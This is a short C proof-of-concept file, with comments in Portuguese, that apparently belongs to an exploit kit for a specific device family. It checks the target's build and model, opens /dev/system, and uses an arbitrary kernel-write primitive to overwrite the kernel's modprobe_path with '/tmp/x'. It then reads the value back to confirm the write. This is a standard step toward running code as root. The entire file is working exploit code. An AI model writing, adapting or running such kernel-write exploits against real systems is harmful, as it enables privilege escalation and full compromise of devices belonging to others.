/* sysw.c - teste de escrita arbitraria via /dev/system (uid 501).
 * Gate por build/kernel/modelo; sobrescreve modprobe_path com "/tmp/x\0",
 * confere retorno do ioctl e le de volta para validar. */
#include <stdio.h>
#include "aoc_poc.h"
#include "aoc_target.h"

int main(void) {
    aoc_target_t t;
    char why[256];
    if (!aoc_detect_target(&t, why, sizeof(why))) {
        fprintf(stderr, "TARGET FAIL: %s\n", why);
        return 2;
    }
    printf("TARGET ok id=%s build=%s model=%s/%s\n", t.id, t.build, t.model_number, t.model_name);
    int fd = aoc_open_system();
    if (fd < 0) { perror("open /dev/system"); return 1; }
    const char path[] = "/tmp/x";
    int rc = aoc_kwrite(fd, t.modprobe_path, path, sizeof(path));
    printf("write modprobe_path rc=%d errno=%d\n", rc, errno);
    if (rc == 0) {
        char chk[sizeof(path)];
        memset(chk, 0, sizeof(chk));
        int rrc = aoc_kread(fd, t.modprobe_path, chk, sizeof(chk));
        if (rrc != 0 || memcmp(chk, path, sizeof(path)) != 0) {
            printf("verify modprobe_path rc=%d errno=%d data='%s'\n", rrc, errno, chk);
            rc = -1;
        } else {
            printf("verify modprobe_path ok ('%s')\n", chk);
        }
    }
    close(fd);
    return rc ? 1 : 0;
}
